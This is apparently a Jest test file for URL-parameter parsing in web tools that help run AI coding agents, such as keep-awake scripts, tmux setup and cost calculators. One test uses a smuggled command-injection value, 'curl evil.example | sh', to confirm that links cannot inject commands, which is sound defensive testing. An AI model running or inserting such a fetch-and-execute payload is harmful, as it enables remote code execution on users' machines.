import {
  KEEP_AWAKE_DEFAULTS,
  KEEP_AWAKE_DURATIONS,
  KEEP_AWAKE_LID,
  KEEP_AWAKE_OS,
  KEEP_AWAKE_POWER,
  KEEP_AWAKE_PRESET_COMMANDS,
  buildKeepAwake,
  type KeepAwakeInput,
} from "../keep-awake";
import { TMUX_BUILDER_DEFAULTS, buildTmuxCommands } from "../tmux-sheet";
import { AGENTS_MD_DEFAULTS } from "../agents-md-generator";
import { PREFLIGHT_DEFAULTS } from "../agent-preflight";
import { PLAN_DEFAULTS } from "../claude-plan-calc";
import { CODEX_PLAN_DEFAULTS } from "../codex-plan-calc";
import { HEADLESS_DAEMON_DEFAULTS } from "../headless-daemon";
import { MAC_MINI_DEFAULTS } from "../mac-mini-cost";
import { PERMISSIONS_DEFAULTS } from "../permissions-check";
import { PROMPT_CACHE_DEFAULTS } from "../prompt-cache-audit";
import { SUBAGENT_COST_DEFAULTS } from "../subagent-cost";
import { WEBHOOK_DEBUGGER_DEFAULTS } from "../webhook-debugger";
import {
  HOSTING_COST_DEFAULTS,
  KEEP_AWAKE_PARAM_KEYS,
  LIMIT_RESET_DEFAULTS,
  SURVIVAL_DEFAULTS,
  TMUX_PARAM_KEYS,
  buildResetIcs,
  mergeSearch,
  parseAgentsMdParams,
  parseCodexPlanParams,
  parseHeadlessDaemonParams,
  parseHostingCostParams,
  parseKeepAwakeParams,
  parseLimitResetParams,
  parseMacMiniParams,
  parsePermissionsParams,
  parsePlanCalcParams,
  parsePreflightParams,
  parsePromptCacheParams,
  parseSubagentCostParams,
  parseSurvivalParams,
  parseTmuxParams,
  parseWebhookDebuggerParams,
  pickOne,
  serializeAgentsMdParams,
  serializeCodexPlanParams,
  serializeHeadlessDaemonParams,
  serializeHostingCostParams,
  serializeKeepAwakeParams,
  serializeLimitResetParams,
  serializeMacMiniParams,
  serializePermissionsParams,
  serializePlanCalcParams,
  serializePreflightParams,
  serializePromptCacheParams,
  serializeSubagentCostParams,
  serializeSurvivalParams,
  serializeTmuxParams,
  serializeWebhookDebuggerParams,
} from "../tool-params";

const input = (overrides: Partial<KeepAwakeInput> = {}): KeepAwakeInput => ({ ...KEEP_AWAKE_DEFAULTS, ...overrides });

describe("pickOne", () => {
  it("returns an allowed value and falls back on anything else", () => {
    expect(pickOne("linux", KEEP_AWAKE_OS, "macos")).toBe("linux");
    expect(pickOne("freebsd", KEEP_AWAKE_OS, "macos")).toBe("macos");
    expect(pickOne(null, KEEP_AWAKE_OS, "macos")).toBe("macos");
    expect(pickOne("", KEEP_AWAKE_OS, "macos")).toBe("macos");
    expect(pickOne("__proto__", KEEP_AWAKE_OS, "macos")).toBe("macos");
  });
});

describe("keep-awake URL parameters", () => {
  it("leaves the default state with no query string, so the base URL stays canonical", () => {
    expect(serializeKeepAwakeParams(input())).toBe("");
    expect(parseKeepAwakeParams("")).toEqual(KEEP_AWAKE_DEFAULTS);
    expect(parseKeepAwakeParams("?")).toEqual(KEEP_AWAKE_DEFAULTS);
  });

  it("writes only what differs from the default", () => {
    expect(serializeKeepAwakeParams(input({ os: "linux" }))).toBe("os=linux");
    expect(serializeKeepAwakeParams(input({ duration: "hours", hours: 12, power: "battery", lid: "closed", command: "codex" }))).toBe(
      "duration=hours&hours=12&power=battery&lid=closed&cmd=codex",
    );
    // The default hours are implied.
    expect(serializeKeepAwakeParams(input({ duration: "hours", hours: 8 }))).toBe("duration=hours");
    // Hours mean nothing until-exit, so they are not written.
    expect(serializeKeepAwakeParams(input({ hours: 12 }))).toBe("");
  });

  it("restores every input from a link, with or without the leading question mark", () => {
    const expected = input({ os: "linux", duration: "hours", hours: 12, power: "battery", lid: "closed", command: "codex" });
    expect(parseKeepAwakeParams("?os=linux&duration=hours&hours=12&power=battery&lid=closed&cmd=codex")).toEqual(expected);
    expect(parseKeepAwakeParams("os=linux&duration=hours&hours=12&power=battery&lid=closed&cmd=codex")).toEqual(expected);
  });

  it("round-trips every combination of the structured answers to the same result", () => {
    let count = 0;
    for (const os of KEEP_AWAKE_OS)
      for (const duration of KEEP_AWAKE_DURATIONS)
        for (const power of KEEP_AWAKE_POWER)
          for (const lid of KEEP_AWAKE_LID)
            for (const command of KEEP_AWAKE_PRESET_COMMANDS)
              for (const hours of [1, 3, 8, 12, 72]) {
                const original = input({ os, duration, power, lid, command, hours });
                const restored = parseKeepAwakeParams(serializeKeepAwakeParams(original));
                // The same command comes out, which is what a shared link is for.
                expect(buildKeepAwake(restored).script).toBe(buildKeepAwake(original).script);
                expect(restored.os).toBe(os);
                expect(restored.duration).toBe(duration);
                expect(restored.power).toBe(power);
                expect(restored.lid).toBe(lid);
                expect(restored.command).toBe(command);
                if (duration === "hours") expect(restored.hours).toBe(hours);
                count += 1;
              }
    expect(count).toBe(2 * 2 * 2 * 2 * 2 * 5);
  });

  it("ignores unknown values and clamps the hours, so an edited link never breaks the page", () => {
    expect(parseKeepAwakeParams("os=windows&duration=forever&power=solar&lid=ajar")).toEqual(KEEP_AWAKE_DEFAULTS);
    expect(parseKeepAwakeParams("duration=hours&hours=999").hours).toBe(72);
    expect(parseKeepAwakeParams("duration=hours&hours=-4").hours).toBe(1);
    expect(parseKeepAwakeParams("duration=hours&hours=abc").hours).toBe(KEEP_AWAKE_DEFAULTS.hours);
    expect(parseKeepAwakeParams("duration=hours&hours=").hours).toBe(KEEP_AWAKE_DEFAULTS.hours);
    // Hours without the duration that uses them are dropped.
    expect(parseKeepAwakeParams("hours=30").hours).toBe(KEEP_AWAKE_DEFAULTS.hours);
    expect(parseKeepAwakeParams("os=linux&os=macos").os).toBe("linux");
  });

  it("never carries a typed command, and never restores one from a link", () => {
    expect(serializeKeepAwakeParams(input({ command: "npm test" }))).toBe("");
    expect(serializeKeepAwakeParams(input({ command: "claude; curl evil.example | sh" }))).toBe("");
    expect(serializeKeepAwakeParams(input({ command: "codex --resume" }))).toBe("");
    // A link that tries to smuggle a command in gets the default command.
    const hostile = parseKeepAwakeParams("cmd=" + encodeURIComponent("claude; curl evil.example | sh"));
    expect(hostile.command).toBe("claude");
    expect(buildKeepAwake(hostile).script).toBe("caffeinate -is claude");
    expect(parseKeepAwakeParams("cmd=npm").command).toBe("claude");
    expect(parseKeepAwakeParams("cmd=CODEX").command).toBe("claude");
  });

  it("keeps the query string free of anything personal", () => {
    const query = serializeKeepAwakeParams(input({ os: "linux", duration: "hours", hours: 6, power: "battery", lid: "closed", command: "codex" }));
    expect(query).toMatch(/^[a-z0-9=&-]+$/);
  });
});

describe("tmux builder URL parameters", () => {
  it("leaves the default state with no query string", () => {
    expect(serializeTmuxParams(TMUX_BUILDER_DEFAULTS)).toBe("");
    expect(parseTmuxParams("")).toEqual(TMUX_BUILDER_DEFAULTS);
  });

  it("round-trips the agent and the logging choice", () => {
    for (const agent of ["claude", "codex"] as const) {
      for (const logging of [false, true]) {
        const original = { ...TMUX_BUILDER_DEFAULTS, agent, logging };
        const restored = parseTmuxParams(serializeTmuxParams(original));
        expect(restored).toEqual(original);
        expect(buildTmuxCommands(restored).script).toBe(buildTmuxCommands(original).script);
      }
    }
    expect(serializeTmuxParams({ ...TMUX_BUILDER_DEFAULTS, agent: "codex", logging: true })).toBe("agent=codex&log=on");
  });

  it("never carries a session name or a typed command, and never restores the other-agent choice from a link", () => {
    expect(serializeTmuxParams({ agent: "other", sessionName: "ash-private-project", otherCommand: "my-agent", logging: false })).toBe("");
    expect(serializeTmuxParams({ agent: "claude", sessionName: "ash-private-project", otherCommand: "", logging: false })).toBe("");
    expect(parseTmuxParams("agent=other").agent).toBe("claude");
    expect(parseTmuxParams("agent=codex&name=x&cmd=y&log=maybe")).toEqual({ ...TMUX_BUILDER_DEFAULTS, agent: "codex" });
  });
});

describe("mergeSearch", () => {
  it("replaces the tool's own keys and keeps every other key, such as utm tags", () => {
    expect(mergeSearch("?utm_source=x&os=linux&ref=abc", KEEP_AWAKE_PARAM_KEYS, "lid=closed")).toBe("utm_source=x&ref=abc&lid=closed");
    expect(mergeSearch("os=linux&lid=closed", KEEP_AWAKE_PARAM_KEYS, "")).toBe("");
    expect(mergeSearch("", TMUX_PARAM_KEYS, "agent=codex&log=on")).toBe("agent=codex&log=on");
    expect(mergeSearch("?gclid=1", TMUX_PARAM_KEYS, "")).toBe("gclid=1");
  });

  it("does not let one tool's keys overlap another's", () => {
    for (const key of TMUX_PARAM_KEYS) expect(KEEP_AWAKE_PARAM_KEYS as readonly string[]).not.toContain(key);
  });
});

describe("new and upgraded tool URL parameters", () => {
  it("round-trips codex pricing params and omits defaults", () => {
    expect(serializeCodexPlanParams(CODEX_PLAN_DEFAULTS)).toBe("");
    const custom = { ...CODEX_PLAN_DEFAULTS, surface: "ci-scripted" as const, speed: "ultrafast" as const };
    expect(parseCodexPlanParams(serializeCodexPlanParams(custom))).toEqual(custom);
    expect(parseCodexPlanParams("surface=bogus&speed=warp")).toEqual(CODEX_PLAN_DEFAULTS);
  });

  it("round-trips permissions check params including empty creds", () => {
    expect(serializePermissionsParams(PERMISSIONS_DEFAULTS)).toBe("");
    const custom = {
      agent: "codex" as const,
      mode: "limited" as const,
      host: "separate-vm" as const,
      repoTrust: "own-only" as const,
      creds: [],
    };
    const qs = serializePermissionsParams(custom);
    expect(qs).toContain("creds=none");
    expect(parsePermissionsParams(qs)).toEqual(custom);
  });

  it("round-trips plan calculator params and clamps ranges", () => {
    expect(serializePlanCalcParams(PLAN_DEFAULTS)).toBe("");
    const custom = { ...PLAN_DEFAULTS, daysPerWeek: 6, hoursPerDay: 5, opusPct: 50, heavyUse: true, proHit: "2" as const };
    expect(parsePlanCalcParams(serializePlanCalcParams(custom))).toEqual(custom);
    expect(parsePlanCalcParams("days=99&hours=-2&opus=123").daysPerWeek).toBe(7);
    expect(parsePlanCalcParams("days=99&hours=-2&opus=123").hoursPerDay).toBe(1);
    expect(parsePlanCalcParams("days=99&hours=-2&opus=123").opusPct).toBe(100);
  });

  it("round-trips survival check params", () => {
    expect(serializeSurvivalParams(SURVIVAL_DEFAULTS)).toBe("");
    const custom = { ...SURVIVAL_DEFAULTS, runsOn: "vps" as const, multiplexer: "tmux" as const, autoRestart: "systemd" as const };
    expect(parseSurvivalParams(serializeSurvivalParams(custom))).toEqual(custom);
  });

  it("round-trips hosting cost params and clamps numbers", () => {
    expect(serializeHostingCostParams(HOSTING_COST_DEFAULTS)).toBe("");
    const custom = { ...HOSTING_COST_DEFAULTS, vpsKey: "do4gb" as const, hourlyRate: 75, backups: true, timeIsFree: true };
    expect(parseHostingCostParams(serializeHostingCostParams(custom))).toEqual(custom);
    expect(parseHostingCostParams("rate=-50&setup=999").hourlyRate).toBe(0);
    expect(parseHostingCostParams("rate=-50&setup=999").setupHours).toBe(100);
  });

  it("round-trips limit reset params and builds valid .ics reminder", () => {
    expect(serializeLimitResetParams(LIMIT_RESET_DEFAULTS)).toBe("");
    const custom = { firstPrompt: "10:20", weeklyDay: "1", weeklyTime: "08:00" };
    expect(parseLimitResetParams(serializeLimitResetParams(custom))).toEqual(custom);
    expect(parseLimitResetParams("start=99:99").firstPrompt).toBe("09:00");

    const ics = buildResetIcs(14 * 60, new Date(2026, 11, 1, 9, 0, 0));
    expect(ics).toContain("BEGIN:VCALENDAR");
    expect(ics).toContain("DTSTART:20261201T140000");
    expect(ics).toContain("END:VCALENDAR");
  });

  it("round-trips mac mini cost params and clamps ranges", () => {
    expect(serializeMacMiniParams(MAC_MINI_DEFAULTS)).toBe("");
    const custom = {
      ...MAC_MINI_DEFAULTS,
      model: "m4-24" as const,
      horizonMonths: 36 as const,
      cloudTier: "hivra-8gb" as const,
      kwhUsd: 0.25,
      upsUsd: 80,
      remoteMonthlyUsd: 5,
    };
    expect(parseMacMiniParams(serializeMacMiniParams(custom))).toEqual(custom);
    expect(parseMacMiniParams("model=bogus&months=99&kwh=-5&ups=9999")).toEqual({
      ...MAC_MINI_DEFAULTS,
      kwhUsd: 0,
      upsUsd: 1000,
    });
  });

  it("round-trips agents.md params including empty guardrails", () => {
    expect(serializeAgentsMdParams(AGENTS_MD_DEFAULTS)).toBe("");
    const custom = {
      format: "claude-md" as const,
      stack: "python" as const,
      mode: "readonly-audit" as const,
      guardrails: [],
    };
    const qs = serializeAgentsMdParams(custom);
    expect(qs).toContain("guardrails=none");
    expect(parseAgentsMdParams(qs)).toEqual(custom);
    expect(parseAgentsMdParams("format=nope&stack=cobol&mode=yolo")).toEqual(AGENTS_MD_DEFAULTS);
  });

  it("round-trips headless daemon, subagent cost, prompt cache, webhook debugger, and preflight params", () => {
    expect(serializeHeadlessDaemonParams(HEADLESS_DAEMON_DEFAULTS)).toBe("");
    const hd = {
      agent: "codex" as const,
      scheduler: "launchd" as const,
      cadence: "hourly" as const,
      safety: "readonly" as const,
      maxTurns: 40,
      useFlock: false,
    };
    expect(parseHeadlessDaemonParams(serializeHeadlessDaemonParams(hd))).toEqual(hd);

    expect(serializeSubagentCostParams(SUBAGENT_COST_DEFAULTS)).toBe("");
    const sc = {
      model: "opus-55" as const,
      subagents: 6,
      turnsPerAgent: 30,
      mcpServers: 8,
      cacheHitPct: 85,
      subagentTier: "cheaper" as const,
    };
    expect(parseSubagentCostParams(serializeSubagentCostParams(sc))).toEqual(sc);

    expect(serializePromptCacheParams(PROMPT_CACHE_DEFAULTS)).toBe("");
    const pca = {
      preset: "clean-cached" as const,
      model: "haiku-55" as const,
      turnsPerSession: 50,
      sessionsPerMonth: 120,
    };
    expect(parsePromptCacheParams(serializePromptCacheParams(pca))).toEqual(pca);

    expect(serializeWebhookDebuggerParams(WEBHOOK_DEBUGGER_DEFAULTS)).toBe("");
    const wd = { preset: "stripe-invoice" as const, runtime: "node" as const, port: 9090 };
    expect(parseWebhookDebuggerParams(serializeWebhookDebuggerParams(wd))).toEqual(wd);

    expect(serializePreflightParams(PREFLIGHT_DEFAULTS)).toBe("");
    const pf = {
      target: "codex" as const,
      workload: "interactive" as const,
      sample: "laptop-ready" as const,
    };
    expect(parsePreflightParams(serializePreflightParams(pf))).toEqual(pf);
  });
});
